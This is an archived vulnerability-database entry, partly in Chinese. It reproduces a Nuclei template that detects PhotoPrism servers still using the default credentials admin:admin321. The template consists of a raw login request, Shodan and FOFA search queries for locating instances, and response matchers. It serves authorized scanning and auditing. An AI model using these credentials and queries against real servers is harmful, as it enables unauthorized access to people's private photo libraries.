---
title: 'photoprism-default-login: PhotoPrism - Default Login'
cve: ''
severity: 高危
type: ''
vendor: photoprism
product: PhotoPrism
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/photoprism-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DQk0NoVrcmGW_VpmOZfk4Jq-p80bqzyeCYDFVd96z306fGWyAj5RJRFbnpMfC-LTX1FjEO9JKjx3xJ-TEyA7Klk
references:
- https://pentest-tools.com/vulnerabilities-exploits/photoprism-default-login_27298
- https://github.com/photoprism/photoprism/issues/161
- https://www.reddit.com/r/photoprism/comments/pxopr8/whats_the_default_password_for_photoprism/
- https://docs.photoprism.app/getting-started/config-options/
- https://docs.photoprism.app/getting-started/docker/
- https://www.truenas.com/community/threads/photoprism-truecharts-defualt-username-password.106933/
- https://github.com/photoprism/photoprism/issues/478
- https://forum.openmediavault.org/index.php?thread/45496-photoprism-default-password/
- https://s4e.io/tools/photoprism-default-login-detection-scanner
- https://cubepath.com/docs/media-and-streaming-servers/photoprism-photo-management-installation
---

# photoprism-default-login: PhotoPrism - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DQk0NoVrcmGW_VpmOZfk4Jq-p80bqzyeCYDFVd96z306fGWyAj5RJRFbnpMfC-LTX1FjEO9JKjx3xJ-TEyA7Klk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：PhotoPrism
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PhotoPrism is an AI-powered photos app for the decentralized web. This template detects instances using default credentials (admin:admin321).

## PoC

```yaml
id: photoprism-default-login

info:
  name: PhotoPrism - Default Login
  author: ritikchaddha
  severity: high
  description: |
    PhotoPrism is an AI-powered photos app for the decentralized web. This template detects instances using default credentials (admin:admin321).
  reference:
    - https://docs.photoprism.app/getting-started/
  metadata:
    verified: true
    max-request: 2
    shodan-query: title:"PhotoPrism"
    fofa-query: title="PhotoPrism"
  tags: photoprism,default-login,misconfig,vuln

variables:
  username: admin
  password: admin321

http:
  - raw:
      - |
        POST /api/v1/session HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","password":"{{password}}","code":""}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "access_token\":", "config\":{")'
          - 'contains(content_type, "application/json")'
        condition: and
# digest: 4a0a0047304502205318cfc8caf67b0a3b4ec350dd72715a12525bdd48852395a37eecc9dc93df1d022100960e54b259db79c397b2992a8fa007dff24873268fe69210ce3615a255394532:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_photoprism-default-login-photoprism-default-login.yaml`](../../pocs/2025/2025_photoprism-default-login-photoprism-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/photoprism-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/photoprism-default-login_27298
- https://github.com/photoprism/photoprism/issues/161
- https://www.reddit.com/r/photoprism/comments/pxopr8/whats_the_default_password_for_photoprism/
- https://docs.photoprism.app/getting-started/config-options/
- https://docs.photoprism.app/getting-started/docker/
- https://www.truenas.com/community/threads/photoprism-truecharts-defualt-username-password.106933/
- https://github.com/photoprism/photoprism/issues/478
- https://forum.openmediavault.org/index.php?thread/45496-photoprism-default-password/
- https://s4e.io/tools/photoprism-default-login-detection-scanner
- https://cubepath.com/docs/media-and-streaming-servers/photoprism-photo-management-installation
